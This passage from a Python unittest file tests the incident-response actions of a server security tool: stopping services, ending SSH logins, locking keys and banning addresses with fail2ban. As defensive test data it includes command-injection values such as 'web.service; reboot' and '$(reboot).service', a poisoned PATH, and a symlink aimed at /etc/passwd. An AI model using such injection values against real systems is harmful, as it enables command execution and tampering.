        self.assertEqual((len(tools), told[1:]), (3, ["- systemctl stop web.service did not end well. It is now: active. Look at the server."]))
        # systemd cannot be asked at all
        os.unlink(self.lab.path("/stub/systemctl"))
        told, tools = self.one(self.lab.record("stop_unit"))
        self.assertEqual((tools, told[1:]), ([], ["- systemd did not answer about web.service (systemctl). Nothing was done."]))

    def test_units_that_are_never_stopped(self):
        """the never-stop list, every pattern, and the owner's own names: refused, and systemd is not even asked"""
        self.lab.write_conf(never_stop="backup.service my-*.service")
        self.assertEqual(act.NEVER_STOP, mod.NEVER_STOP)       # the sender (no button) and the actor (refusal) have the same list
        units = NEVER + ("backup.service", "my-app.service")
        for unit in units:
            self.assertTrue(act.never_stop(unit, ["backup.service", "my-*.service"]), unit)
            self.assertTrue(mod.never_stop(unit, ["backup.service", "my-*.service"]), unit)
        for unit in ("web.service", "nginx.service", "pm2-root.service", "ssh-agent.service", "mysystemd-x.service", "backup2.service"):
            self.assertFalse(act.never_stop(unit, ["backup.service", "my-*.service"]), unit)
            self.assertFalse(mod.never_stop(unit, ["backup.service", "my-*.service"]), unit)
        for unit in ("init.scope", "session-3.scope", "docker.socket", "-.mount", "cron.timer", "", "-x.service"):
            self.assertTrue(act.never_stop(unit), unit)
        codes = {self.lab.record("stop_unit", unit=unit, label="Stop " + unit[:30], about="the service " + unit): unit for unit in units}
        told = []
        for part in [list(codes)[i:i + 13] for i in range(0, len(codes), 13)]:      # (one run takes 20 orders at most)
            rc, got, tools = self.go(*part)
            self.assertEqual((rc, tools), (0, []))
            told += got
        self.assertEqual(sorted(line for lines in told for line in lines[1:]),
                         sorted("- auto_sec never stops %s (it is on the never-stop list). Nothing was done." % unit for unit in units))
        self.assertEqual(len(told), len(units))
        self.assertEqual(self.lab.read("/stub/states"), b"")
        # a name that is no service at all cannot even stand in a record
        for unit in ("init.scope", "docker.socket", "web.service; reboot", "-x.service", "a b.service", "$(reboot).service"):
            rc, got, tools = self.go(self.lab.record("stop_unit", unit=unit))
            self.assertEqual((rc, got, tools), (0, [[DAMAGED]], []), unit)

    def keyed(self, **more):
        """A root login with a key from 203.0.113.5: its record, its session, its key file."""
        self.lab.write("/root/.ssh/authorized_keys", KNOWN_KEY + "\n" + KEY_A + "\n", 0o600)
        self.lab.session(12)
        self.lab.logins((4101, "root", "203.0.113.5", "publickey", FP_A, False))
        fields = {"method": "publickey", "fp": FP_A}
        fields.update(more)
        return self.lab.record("not_me", **fields)

    def test_not_me_for_a_login_with_a_key(self):
        """Not me: the session is ended, and the other open sessions of the same key; the key is locked; the address is blocked through fail2ban"""
        code = self.keyed()
        self.lab.session(14, leader=4102, host="198.51.100.9")         # the same key, from another address: ended too
        self.lab.session(15, name="deploy", leader=4103)               # the same key for another account: not this button's
        self.lab.session(16, leader=4104)                              # root with another key
        self.lab.session("c2", name="root", leader=4105, host="")      # root on the console
        self.lab.logins((4101, "root", "203.0.113.5", "publickey", FP_A, False), (4102, "root", "198.51.100.9", "publickey", FP_A, False),
                        (4103, "deploy", "203.0.113.5", "publickey", FP_A, False), (4104, "root", "203.0.113.5", "publickey", FP_B, False),
                        (4105, "root", "", "", "", False))
        told, tools = self.one(code)
        self.assertEqual(tools, [["loginctl", "list-sessions", "--no-legend"]]
                         + [["loginctl", "show-session", s] + SHOW for s in ("12", "14", "15", "16", "c2")]
                         + [["loginctl", "terminate-session", "12"], ["loginctl", "terminate-session", "14"],
                            ["sshd", "-T", "-C", "user=root,host=localhost,addr=127.0.0.1"],
                            ["fail2ban-client", "status", "sshd"], ["fail2ban-client", "set", "sshd", "banip", "203.0.113.5"]])
        self.assertEqual(told, [
            '"Not me" was pressed for the SSH login of root from 203.0.113.5 (%s UTC).' % hhmm(self.now - 60),
            "- The login was ended (session 12).",
            "- Another open login with the same key was ended (session 14).",
            "- The key was locked: 1 line in /root/.ssh/authorized_keys.",
            "- The address 203.0.113.5 is blocked for a while (fail2ban, jail sshd).",
            "To put the key and the address back: auto-sec-act undo %s (as root on the server)" % code[:8]])
        self.assertEqual(self.lab.sessions(), ["15", "16", "c2"])
        self.assertEqual(self.lab.read("/stub/banned"), b"203.0.113.5\n")
        lines = self.lab.read("/root/.ssh/authorized_keys").decode().split("\n")
        self.assertEqual((lines[0], lines[2], len(lines)), (KNOWN_KEY, "", 3))
        self.assertRegex(lines[1], r"^# auto_sec locked this key \(20[0-9-]{8} [0-9:]{8} UTC, button %s\): %s$" % (code[:8], re.escape(KEY_A)))
        undo = load(self.own(code + ".undo.json"))
        self.assertEqual((undo["ban"], undo["unit"], len(undo["keys"])), ("203.0.113.5", "", 1))
        self.assertEqual({k: v for k, v in undo["keys"][0].items() if k != "lines"},
                         {"user": "root", "fp": FP_A, "path": "/root/.ssh/authorized_keys"})
        self.assertEqual([[base64.b64decode(x).decode() for x in pair] for pair in undo["keys"][0]["lines"]], [[lines[1], KEY_A]])
        # the break-in watcher is told that this change is auto_sec's own
        self.assertRegex(self.lab.read("/var/lib/auto-sec/act/changed").decode(),
                         r"^20[0-9-]{8} [0-9:]{8} UTC [0-9]{10} lock %s /root/\.ssh/authorized_keys\n$" % re.escape(FP_A))

    def test_not_me_for_other_logins(self):
        """a password login (no key to lock), a console login (its session only), a login that has ended, a session that will not end, logind down"""
        lab = self.lab
        lab.session(12)
        code = lab.record("not_me")
        told, tools = self.one(code)
        self.assertEqual(tools[-3:], [["loginctl", "terminate-session", "12"], ["fail2ban-client", "status", "sshd"],
                                      ["fail2ban-client", "set", "sshd", "banip", "203.0.113.5"]])
        self.assertEqual(told[1:], ["- The login was ended (session 12).",
                                    "- The login was made with a password, not with a key: no key was locked. Change that "
                                    "account's password.",
                                    "- The address 203.0.113.5 is blocked for a while (fail2ban, jail sshd).",
                                    "To put the address back: auto-sec-act undo %s (as root on the server)" % code[:8]])
        # the console: no key and no address belong to it
        lab.session("c7", leader=281, host="")
        told, tools = self.one(lab.record("not_me", pid=281, rhost="", method="console",
                                          about="the console login of root (11:06 UTC)"))
        self.assertEqual(tools, [["loginctl", "list-sessions", "--no-legend"], ["loginctl", "show-session", "c7"] + SHOW,
                                 ["loginctl", "terminate-session", "c7"]])
        self.assertEqual(told, ['"Not me" was pressed for the console login of root (11:06 UTC).', "- The login was ended (session c7)."])
        # how the login was made is not known (sshd's line never came): said
        lab.session(13, leader=4140)
        told, _tools = self.one(lab.record("not_me", pid=4140, method=""))
        self.assertEqual(told[1:3], ["- The login was ended (session 13).", "- How the login was made is not known: no key was locked."])
        # the login is over already; the key and the address are still dealt with
        code = self.keyed()
        lab.write("/stub/sessions", "")
        told, tools = self.one(code)
        self.assertEqual(told[1:4], ["- The login had ended already.", "- The key was locked: 1 line in /root/.ssh/authorized_keys.",
                                     "- The address 203.0.113.5 is blocked for a while (fail2ban, jail sshd)."])
        self.assertNotIn("terminate-session", [t[1] for t in tools])
        # a session that loginctl cannot end
        lab.session(12)
        lab.write("/stub/terminate-fails", "")
        told, _tools = self.one(lab.record("not_me"))
        self.assertEqual(told[1], "- loginctl could not end session 12 (the login).")
        self.assertEqual(lab.sessions(), ["12"])
        # logind does not answer
        lab.write("/stub/logind-down", "")
        told, tools = self.one(lab.record("not_me"))
        self.assertEqual((told[1], tools[0], len([t for t in tools if t[0] == "loginctl"])),
                         ("- logind did not answer (loginctl): the login was NOT ended.", ["loginctl", "list-sessions", "--no-legend"], 1))

    def test_the_session_must_be_the_login(self):
        """the session is found by the process that opened it and by the account; another account, another process or a later process with the same number is not it"""
        lab = self.lab
        ended = "- The login was ended (session %s)."
        gone = "- The login had ended already."
        lab.session(12, name="deploy")                                 # the process id fits, the account does not
        lab.session(13, leader=4999)                                   # the account fits, the process id does not
        self.assertEqual(self.one(lab.record("not_me", method="console", rhost=""))[0][1:], [gone])
        self.assertEqual(lab.sessions(), ["12", "13"])
        # a login that looks around: the watcher named the session and the process that opened it
        lab.write("/stub/sessions", "")
        lab.session(12)
        lab.session(21, leader=4300)
        self.assertEqual(self.one(lab.record("not_me", ses="21", pid=4300, method="console", rhost=""))[0][1:], [ended % "21"])
        lab.session(22, leader=4301)
        self.assertEqual(self.one(lab.record("not_me", ses="22", pid=0, method="console", rhost=""))[0][1:], [ended % "22"])
        lab.session(23, leader=4302)
        self.assertEqual(self.one(lab.record("not_me", ses="23", pid=9999, method="console", rhost=""))[0][1:], [gone])    # not that process
        self.assertEqual(self.one(lab.record("not_me", ses="24", pid=4302, method="console", rhost=""))[0][1:], [gone])    # not that session
        self.assertEqual(lab.sessions(), ["12", "23"])
        # A process number is used again some day. The process that leads the session started long
        # after the login of the record: it is another login, and it is left alone.
        ticks = os.sysconf("SC_CLK_TCK")
        lab.write("/proc/stat", "cpu  1 2 3\nbtime %d\nprocesses 5\n" % (self.now - 100000))
        stat_line = "4101 (sshd: root@pts/0) S 1 4101 4101 0 -1 4194560 100 0 0 0 1 2 0 0 20 0 1 0 %d 1000000 100\n"
        lab.write("/proc/4101/stat", stat_line % ((100000 + 3600) * ticks))                    # started an hour from now
        self.assertEqual(self.one(lab.record("not_me", method="console", rhost=""))[0][1:], [gone])
        self.assertEqual(lab.sessions(), ["12", "23"])
        lab.write("/proc/4101/stat", stat_line % ((100000 - 600) * ticks))                     # started before the login
        self.assertEqual(self.one(lab.record("not_me", method="console", rhost=""))[0][1:], [ended % "12"])

    def test_the_key_that_is_never_locked_and_the_address_that_is_not_blocked(self):
        """a quiet key or one on the never-lock list is not locked; no block with block = false, for this server itself, for a name instead of a number, while a quiet login is open from there, or without the jail"""
        lab = self.lab
        lab.write_conf(never_lock=FP_C)

        def press(**more):
            lab.write("/stub/sessions", "")
            lab.write("/stub/banned", "")
            told, tools = self.one(self.keyed(**more))
            return told[2:], [t[1:] for t in tools if t[0] == "fail2ban-client"], [t for t in tools if t[0] == "sshd"]
        never = "- The key is one of your quiet keys, or on your list of keys that are never locked: it was NOT locked."
        blocked = "- The address %s is blocked for a while (fail2ban, jail sshd)."
        for fp in (QUIET_FP, FP_C):
            told, f2b, sshd = press(fp=fp)
            self.assertEqual((told[0], sshd, len(f2b)), (never, [], 2), fp)
        self.assertEqual(lab.read("/root/.ssh/authorized_keys"), (KNOWN_KEY + "\n" + KEY_A + "\n").encode())
        told, f2b, _sshd = press(fp="")
        self.assertEqual(told[0], "- The key's fingerprint is not known: the key was NOT locked.")
        # the address
        for rhost, want, calls in (
                ("127.0.0.1", "- The login came from this server itself (127.0.0.1): no address was blocked.", []),
                ("::1", "- The login came from this server itself (::1): no address was blocked.", []),
                ("0.0.0.0", "- The login came from this server itself (0.0.0.0): no address was blocked.", []),
                ("host.example.com", "- The address is not known as a number (host.example.com): it was not blocked.", []),
                ("fe80::1%eth0", "- The address is not known as a number (fe80::1%eth0): it was not blocked.", []),
                ("203.0.113.5 ; reboot", "- The address is not known as a number (203.0.113.5 ; reboot): it was not blocked.", []),
                ("2001:db8::5", blocked % "2001:db8::5", [["status", "sshd"], ["set", "sshd", "banip", "2001:db8::5"]]),
                ("2001:DB8:0:0:0:0:0:5", blocked % "2001:db8::5", [["status", "sshd"], ["set", "sshd", "banip", "2001:db8::5"]]),
                ("198.51.100.77", blocked % "198.51.100.77", [["status", "sshd"], ["set", "sshd", "banip", "198.51.100.77"]])):
            told, f2b, _sshd = press(rhost=rhost)
            self.assertEqual((told[1], f2b), (want, calls), rhost)
        # a quiet login is open from the same address: it may be the owner's own
        code = self.keyed()
        lab.session(30, name="deploy", leader=4200)
        lab.logins((4101, "root", "203.0.113.5", "publickey", FP_A, False), (4200, "deploy", "203.0.113.5", "publickey", QUIET_FP, True))
        told, tools = self.one(code)
        self.assertEqual(told[-2], "- A quiet login from 203.0.113.5 is open or was seen lately: the address was NOT blocked, it may be your own.")
        self.assertEqual(([t for t in tools if t[0] == "fail2ban-client"], lab.sessions()), ([], ["30"]))
        # ... a quiet login from there that is over does not count
        lab.write("/stub/sessions", "")
        code = self.keyed()
        lab.logins((4101, "root", "203.0.113.5", "publickey", FP_A, False), (4200, "deploy", "203.0.113.5", "publickey", QUIET_FP, True))
        self.assertEqual(self.one(code)[0][-2], blocked % "203.0.113.5")
        # block = false
        lab.write_conf(block="false")
        told, f2b, _sshd = press()
        self.assertEqual((len(told), f2b), (2, []))                    # (the key, and how to put it back)
        lab.write_conf(block="true")
        # fail2ban's jail sshd is not active, or does not take the address
        os.unlink(lab.path("/stub/jail"))
        told, f2b, _sshd = press()
        self.assertEqual((told[1], f2b), ("- The address 203.0.113.5 was NOT blocked: fail2ban's jail sshd is not active.", [["status", "sshd"]]))
        lab.write("/stub/jail", "")
        lab.write("/stub/ban-fails", "")
        told, f2b, _sshd = press()
        self.assertEqual((told[1], len(f2b), lab.read("/stub/banned")), ("- fail2ban did not take the block of 203.0.113.5.", 2, b""))

    def test_lock_this_key(self):
        """Lock this key: the one key of the one account, in every key file the SSH server reads; never a quiet key; an account that is gone"""
        lab = self.lab
        lab.write("/root/.ssh/authorized_keys", KNOWN_KEY + "\n" + KEY_A + "\n", 0o600)
        lab.write("/root/.ssh/authorized_keys2", "# old\n" + KEY_A + " again\n", 0o600)
        lab.write("/home/deploy/.ssh/authorized_keys", KEY_A + "\n", 0o600)
        code = lab.record("lock_key")
        told, tools = self.one(code)
        self.assertEqual(tools, [["sshd", "-T", "-C", "user=root,host=localhost,addr=127.0.0.1"]])
        self.assertEqual(told, ['"Lock this key" was pressed for the SSH key %s of root.' % FP_A,
                                "- The key was locked: 1 line in /root/.ssh/authorized_keys.",
                                "- The key was locked: 1 line in /root/.ssh/authorized_keys2.",
                                "To put the key back: auto-sec-act undo %s (as root on the server)" % code[:8]])
        self.assertEqual(lab.read("/home/deploy/.ssh/authorized_keys"), (KEY_A + "\n").encode())       # another account's file
        self.assertEqual(lab.read("/root/.ssh/authorized_keys2").count(b"# auto_sec locked this key ("), 1)
        self.assertEqual(lab.read("/stub/banned"), b"")
        # a quiet key, an account that is not there, a key that is not in the files
        told, tools = self.one(lab.record("lock_key", fp=QUIET_FP))
        self.assertEqual((told[1:], tools), (["- The key is one of your quiet keys, or on your list of keys that are never locked: "
                                              "it was NOT locked."], []))
        told, tools = self.one(lab.record("lock_key", user="ghost"))
        self.assertEqual((told[1:], tools), (["- The account ghost does not exist on this server. No key was locked."], []))
        told, _tools = self.one(lab.record("lock_key", fp=FP_B))
        self.assertEqual(told[1:], ["- The key was not found in root's key files. It was NOT locked."])

    def test_an_order_is_not_trusted(self):
        """an order that cannot be read is dropped; what to do never comes from an order; the record is checked field by field, and a damaged or old one does nothing"""
        lab = self.lab
        lab.session(12)
        good = lab.record("stop_unit")
        code = good.encode()
        fine = b"v=1\0code=" + code + b"\0by=111111111\0name=Alex\0ts=%d\0end=1\0" % self.now
        self.assertEqual(act.read_order(lab.order("", raw=fine)), {"code": good, "by": "111111111", "name": "Alex", "ts": self.now})
        os.unlink(os.path.join(lab.orders_dir, lab.orders()[0][0]))
        bad = [b"", b"v=1\0end=1\0", fine[:-1], fine[4:], fine + b"x", fine.replace(b"v=1", b"v=2"), fine.replace(b"\0ts=", b"\0tt="),
               fine.replace(b"name=Alex\0", b""), fine.replace(b"by=111111111", b"by=owner"), fine.replace(b"by=111111111", b"by=0"),
               fine.replace(b"by=111111111", b"by=-5"), fine.replace(code, code.upper()), fine.replace(code, code[:-1]),
               fine.replace(code, b"../" + code[3:]), fine.replace(b"ts=", b"ts=x"), fine.replace(b"\0end=1", b"\0by=222222222\0end=1"),
               # an order that tries to say what to do: there is no such field
               fine.replace(b"\0end=1", b"\0kind=stop_unit\0unit=ssh.service\0end=1"),
               fine.replace(b"\0end=1", b"\0cmd=reboot\0end=1"), fine.replace(b"\0end=1", b"\0end=1\0end=1"),
               fine.replace(b"name=Alex", b"name=" + b"x" * 2000), b"\0" * 500, os.urandom(300),
               json.dumps({"code": good, "by": OWNER}).encode()]
        for raw in bad:
            lab.order("", raw=raw)
        rc, told, tools = self.go()
        self.assertEqual((rc, told, tools), (0, [], []))
        rc, told, tools = self.go()
        self.assertEqual((rc, told, tools, lab.orders()), (0, [], [], []))
        self.assertEqual([line.split("  ")[1:] for line in lab.done_log()],
                         [["-", "-", "by -", "dropped: not a readable order"]] * len(bad))
        self.assertFalse(os.path.exists(self.own(good + ".done")))
        # an order for a button nobody made
        rc, told, tools = self.go("0" * 32)
        self.assertEqual((rc, told, tools), (0, [], []))
        self.assertEqual(lab.done_log()[-1].split("  ")[1:], ["00000000", "-", "by 111111111", "dropped: no record of this button"])
        # the record, each field damaged in turn
        whole = load(os.path.join(lab.actions, lab.record("not_me", method="publickey", fp=FP_A, ses="12") + ".json"))
        cases = [("kind", "reboot"), ("kind", None), ("kind", ["not_me"]), ("unit", "ssh.service; reboot"), ("unit", "x.socket"),
                 ("unit", 5), ("pid", 1), ("pid", -5), ("pid", 4194304), ("pid", "4101"), ("pid", True), ("pid", 1.5),
                 ("ses", "x1"), ("ses", "1234567890123"), ("ses", "c"), ("ses", 12), ("fp", "MD5:aa:bb"), ("fp", FP_A + "A"),
                 ("fp", FP_A[:-1] + "!"), ("fp", None), ("user", "Root"), ("user", "ro ot"), ("user", "root\n"), ("user", ""),
                 ("user", "r" * 40), ("user", 0), ("rhost", "x" * 300), ("rhost", 5), ("rhost", "203.0.113.5\x00"),
                 ("method", ["publickey"]), ("method", "m" * 41), ("label", "a\x1bb"), ("label", "x" * 81), ("label", None),
                 ("about", None), ("about", "caf" + chr(233)), ("v", 2), ("v", "1"), ("code", "0" * 32), ("code", None),
                 ("expires", "soon"), ("expires", None), ("t", 0), ("t", None), ("t", "x")]
        codes = [self.spoil(key, value) for key, value in cases]
        for key in ("v", "kind", "t", "expires", "label", "about", "user", "pid", "ses", "rhost", "method", "fp", "unit"):
            codes.append(self.spoil(key))
        for body in (b"{ not json", b"[]", b'"x"', json.dumps(dict(whole, more="x" * 9000)).encode(), b""):
            code = os.urandom(16).hex()
            lab.write("/var/lib/auto-sec/detect/actions/%s.json" % code, body)
            codes.append(code)
        code = os.urandom(16).hex()
        os.symlink(os.path.join(lab.actions, good + ".json"), os.path.join(lab.actions, code + ".json"))    # a link to a good record
        codes.append(code)
        got = []
        while codes:
            rc, told, tools = self.go(*codes[:20])
            self.assertEqual((rc, tools), (0, []))
            got += told
            del codes[:20]
        self.assertEqual(got, [[DAMAGED]] * (len(cases) + 13 + 5 + 1))
        self.assertGreater(len(got), 60)
        self.assertEqual(lab.sessions(), ["12"])
        self.assertEqual([n for n in os.listdir(lab.own) if n.endswith(".done")], [])
        self.assertEqual(set(line.split("  ")[4] for line in lab.done_log()[-20:]), {"nothing done: the record of this button is damaged"})
        # 24 hours: a record that is too old does nothing
        rc, told, tools = self.go(lab.record("stop_unit", expires=self.now - 1))
        self.assertEqual((rc, told, tools), (0, [[TOO_OLD]], []))
        # and the good record still works, once
        self.assertEqual(len(self.one(good)[1]), 3)

    def test_one_button_one_action(self):
        """a second order for the same button is dropped: the service is stopped once, the result comes once"""
        code = self.lab.record("stop_unit")
        self.lab.order(code, ts=self.now)
        rc, told, tools = self.go(code)                    # two orders at once
        self.assertEqual((rc, len(told), len(tools)), (0, 1, 3))
        self.lab.write("/stub/states", "")                 # the owner has started it again
        rc, told, tools = self.go(code)                    # and a third one later
        self.assertEqual((rc, told, tools), (0, [], []))
        self.assertEqual([line.split("  ")[4][:40] for line in self.lab.done_log()],
                         ["web.service was stopped. It is now: inac", "dropped: this button was used before",
                          "dropped: this button was used before"])
        # an order that waited too long (the unit that starts the actor was down): nothing is done any more, and it is said
        for ts in (self.now - 700, self.now + 1000):
            code = self.lab.record("stop_unit")
            self.lab.order(code, ts=ts)
            r = self.lab.act("run")
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual([text.split("\n")[2:] for _short, text in self.lab.results()], [[
                "- auto_sec could only look at this press now, long after it was made. Nothing was done. If it is still "
                "needed, do it by hand on the server."]])
            self.assertEqual(self.lab.tools(), [])
            self.assertTrue(os.path.exists(self.own(code + ".done")))      # the button is used all the same

    def test_buttons_off_or_no_settings(self):
        """buttons = false, or no settings file: an order that comes all the same is not acted on, and the owner is told so (the listener answered "Working on it" a moment before the buttons were switched off)"""
        code = self.lab.record("stop_unit")
        self.lab.write_conf(buttons="false")
        self.assertEqual(self.go(code), (0, [[OFF]], []))
        os.unlink(self.lab.path("/etc/auto-sec/detect.conf"))
        self.assertEqual(self.go(code), (0, [[OFF]], []))
        self.assertEqual([line.split("  ")[4] for line in self.lab.done_log()], ["nothing done: buttons are off on this server"] * 2)
        self.assertEqual((self.lab.orders(), os.path.exists(self.own(code + ".done"))), ([], False))

    def test_the_folder_of_the_orders(self):
        """whatever lies in the folder of the orders: a link, a pipe, a folder, a huge file, a file with another name. Nothing hangs, nothing is followed, and the folder is empty afterwards"""
        lab = self.lab
        target = lab.write("/root/target", "do not touch\n")
        os.symlink(target, os.path.join(lab.orders_dir, "o.1111-link.ord"))
        os.mkfifo(os.path.join(lab.orders_dir, "o.2222-pipe.ord"))
        os.mkdir(os.path.join(lab.orders_dir, "o.3333-folder.ord"))
        lab.write("/var/spool/auto-sec/orders/o.4444-huge.ord", b"v=1\0" + b"x" * 100000 + b"\0end=1\0")
        lab.write("/var/spool/auto-sec/orders/README", "no order\n")
        lab.write("/var/spool/auto-sec/orders/o.5.ord", "name too short\n")
        os.mkdir(os.path.join(lab.orders_dir, "a-folder"))
        os.symlink("/nowhere", os.path.join(lab.orders_dir, "dangling"))
        fresh = lab.write("/var/spool/auto-sec/orders/.tmp.fresh", "still being written")
        old = lab.write("/var/spool/auto-sec/orders/.tmp.old", "left behind")
        os.utime(old, (time.time() - 7200, time.time() - 7200))
        code = lab.record("stop_unit")
        began = time.time()
        rc, told, tools = self.go(code)
        self.assertLess(time.time() - began, 20)
        self.assertEqual((rc, len(told), len(tools)), (0, 1, 3))
        self.assertEqual(os.listdir(lab.orders_dir), [".tmp.fresh"])
        self.assertEqual((lab.read("/root/target"), os.path.exists(fresh)), (b"do not touch\n", True))
        # something that cannot be removed: the run says so with its exit code (the unit fails, and its own unit tells the owner)
        os.makedirs(os.path.join(lab.orders_dir, "full", "of"))
        r = lab.act("run")
        self.assertEqual((r.returncode, "Traceback" in r.stderr), (1, False), r.stderr)
        shutil.rmtree(os.path.join(lab.orders_dir, "full"))
        # no more than 20 orders in one run: the rest waits for the next one
        codes = [lab.record("stop_unit", unit="job%d.service" % n, label="Stop job%d.service" % n,
                            about="the service job%d.service" % n) for n in range(25)]
        rc, told, tools = self.go(*codes)
        self.assertEqual((rc, len(told), len(lab.orders())), (0, 20, 6))           # (5 orders and the hidden file)
        self.assertEqual([lines[0] for lines in told], ['"Stop job%d.service" was pressed for the service job%d.service.' % (n, n)
                                                        for n in range(20)])        # oldest first
        rc, told, tools = self.go()
        self.assertEqual((rc, len(told), os.listdir(lab.orders_dir)), (0, 5, [".tmp.fresh"]))

    def test_the_tools_are_started_with_care(self):
        """a tool is started from the system's own folders, with a list of words, a clean environment and a time limit; one that hangs is given up"""
        lab = self.lab
        lab.write("/root/.ssh/authorized_keys", KEY_A + "\n", 0o600)
        lab.order(lab.record("lock_key"), ts=self.now)
        env = dict(os.environ, SECRET_OF_THE_OWNER="hunter2", PATH="/tmp/evil:" + os.environ.get("PATH", ""), LD_PRELOAD="")
        r = subprocess.run([sys.executable, "-I", ACT, "--root", lab.root, "run"], capture_output=True, text=True, timeout=60,
                           env=env, cwd=lab.path("/home/deploy"))
        self.assertEqual(r.returncode, 0, r.stderr)
        got = dict(line.split("=", 1) for line in lab.read("/stub/env").decode().split("\n") if "=" in line)
        self.assertEqual((got.pop("PATH"), got.pop("LC_ALL"), got.pop("LANG")), ("/usr/sbin:/usr/bin:/sbin:/bin", "C", "C"))
        self.assertEqual(sorted(set(got) - {"PWD", "OLDPWD", "SHLVL", "_"}), [])   # (what the shell of the stand-in adds itself)
        self.assertEqual(got.get("PWD", "/"), "/")
        lab.results()
        # where a tool is looked for: the system's four folders, and never the PATH
        act.ROOT = ""
        try:
            self.assertIn(act.tool_path("sh"), ("/usr/bin/sh", "/bin/sh"))
            for name in ("no-such-tool-here", "", ".", "..", "../bin/sh", "../../" + sys.executable.lstrip("/"), "/bin/sh", "sh "):
                self.assertEqual(act.tool_path(name), "", name)        # a name leads into no other folder
            self.assertEqual(act.TOOL_DIRS, ("/usr/bin", "/usr/sbin", "/bin", "/sbin"))
        finally:
            act.ROOT = lab.root
        self.assertEqual(act.tool_path("systemctl"), lab.root + "/stub/systemctl")
        # a tool that is not there, and one that hangs
        self.assertEqual(act.run_tool("no-such-tool-here", ["x"], 5), (-1, ""))
        lab.write("/stub/loginctl", SLOW_STUB, 0o755)
        began = time.time()
        self.assertEqual(act.run_tool("loginctl", ["list-sessions", "--no-legend"], 1), (-1, ""))
        self.assertLess(time.time() - began, 5)
        # all the tools of one order have one time limit together: when it is used up, nothing more is started
        act.DEADLINE[0] = time.monotonic() + 1
        began = time.time()
        self.assertEqual(act.run_tool("loginctl", ["list-sessions", "--no-legend"], 15), (-1, ""))
        self.assertLess(time.time() - began, 5)
        calls = len(lab.tools())
        self.assertEqual(act.run_tool("systemctl", ["is-active", "--", "web.service"], 15), (-1, ""))
        self.assertEqual(len(lab.tools()), 0)              # not even started
        self.assertGreaterEqual(calls, 0)
        act.DEADLINE[0] = float("inf")
        self.assertEqual(act.run_tool("systemctl", ["is-active", "--", "web.service"], 15), (0, "active\n"))

    def test_undo(self):
        """undo puts a locked key line back and takes the block off the address; a line that was changed by hand since is left alone; a stopped service is not started"""
        lab = self.lab
        before = (KNOWN_KEY + "\n" + KEY_A + "\n").encode()
        code = self.keyed()
        self.one(code)
        self.assertNotEqual(lab.read("/root/.ssh/authorized_keys"), before)
        r = lab.act("list")
        self.assertEqual(r.returncode, 0, r.stderr)
        out = r.stdout.split("\n")
        self.assertEqual((out[0], out[2]), ("What auto_sec's buttons did in the last 30 days (1):",
                                           "What can be put back (auto-sec-act undo CODE):"))
        self.assertRegex(out[1], r"^  20[0-9-]{8} [0-9:]{8} UTC  %s  not_me  by 111111111  The login was ended" % code[:8])
        self.assertRegex(out[3], r"^  %s  20[0-9-]{8} [0-9:]{8} UTC  1 line in /root/\.ssh/authorized_keys; the block of 203\.0\.113\.5$" % code[:8])
        r = lab.act("undo", code[:8])
        self.assertEqual((r.returncode, r.stderr), (0, ""))
        self.assertEqual(r.stdout.split("\n"), ["1 line of root put back in /root/.ssh/authorized_keys: the key can log in again.",
                                                "The block of 203.0.113.5 was taken off (fail2ban, jail sshd).", ""])
        self.assertEqual((lab.read("/root/.ssh/authorized_keys"), lab.read("/stub/banned")), (before, b""))
        self.assertEqual(lab.tools()[-1], ["fail2ban-client", "set", "sshd", "unbanip", "203.0.113.5"])
        self.assertRegex(lab.read("/var/lib/auto-sec/act/changed").decode().split("\n")[1],
                         r"^20[0-9-]{8} [0-9:]{8} UTC [0-9]{10} undo %s /root/\.ssh/authorized_keys$" % re.escape(FP_A))
        # ... in the very form the break-in watcher reads: it then tells the key that came back in a note, not as an alert
        watcher = load_program("auto_sec_breakin", BREAKIN)
        got = [watcher.BUTTONS_LINE.fullmatch(line) for line in lab.read("/var/lib/auto-sec/act/changed").decode().split("\n")[:-1]]
        self.assertEqual([m.groups()[1:] if m else None for m in got],
                         [("lock", FP_A, "/root/.ssh/authorized_keys"), ("undo", FP_A, "/root/.ssh/authorized_keys")])
        self.assertTrue(all(abs(int(m.group(1)) - time.time()) < 120 for m in got))
        self.assertEqual(watcher.BUTTONS_CHANGED, act.OWN + "/changed")
        self.assertRegex(lab.done_log()[-1], r"  %s  undo  by root on the server  1 line put back in /root/\.ssh/authorized_keys; "
                                             r"the block of 203\.0\.113\.5 taken off$" % code[:8])
        # a second time: nothing
        r = lab.act("undo", code)
        self.assertEqual((r.returncode, r.stdout, lab.tools()), (0, "This was put back before. Nothing was done.\n", []))
        self.assertIn("  nothing", lab.act("list").stdout.split("\n"))
        # two locked lines; the owner changed one of them by hand since: that one is left as it is
        lab.write("/stub/sessions", "")
        lab.write("/root/.ssh/authorized_keys", KEY_A + "\n" + KNOWN_KEY + "\n" + KEY_A + " again\n", 0o600)
        code = lab.record("lock_key")
        self.one(code)
        text = lab.read("/root/.ssh/authorized_keys").decode()
        lab.write("/root/.ssh/authorized_keys", text.replace(" again\n", " again, edited by hand\n"), 0o600)
        r = lab.act("undo", code[:12])
        self.assertEqual(r.stdout.split("\n"), [
            "1 line of root put back in /root/.ssh/authorized_keys: the key can log in again.",
            "1 line in /root/.ssh/authorized_keys: is no longer the locked form that auto_sec wrote (changed by hand, or gone). Left as it is.",
            ""])
        lines = lab.read("/root/.ssh/authorized_keys").decode().split("\n")
        self.assertEqual((lines[0], lines[1]), (KEY_A, KNOWN_KEY))
        self.assertTrue(lines[2].startswith("# auto_sec locked this key (") and lines[2].endswith(KEY_A + " again, edited by hand"))
        # the file is gone, or a link by now: nothing is put back, and it is said
        lab.write("/root/.ssh/authorized_keys", KEY_A + "\n", 0o600)
        code = lab.record("lock_key")
        self.one(code)
        os.unlink(lab.path("/root/.ssh/authorized_keys"))
        os.symlink("/etc/passwd", lab.path("/root/.ssh/authorized_keys"))
        r = lab.act("undo", code)
        self.assertEqual((r.returncode, r.stdout), (0, "/root/.ssh/authorized_keys: nothing was put back (it is a link that leads out of its folder).\n"
                                                    "There was nothing to put back.\n"))
        os.unlink(lab.path("/root/.ssh/authorized_keys"))
        # a stopped service is not started: the command is printed
        code = lab.record("stop_unit")
        self.one(code)
        r = lab.act("undo", code[:8])
        self.assertEqual((r.returncode, r.stdout, lab.tools()), (0, "auto_sec starts no service. To start it again: systemctl start web.service\n", []))
        self.assertEqual(lab.read("/stub/states"), b"web.service inactive\n")
        # fail2ban does not take the block off: said, with the command, and undo can be tried again
        lab.session(12)
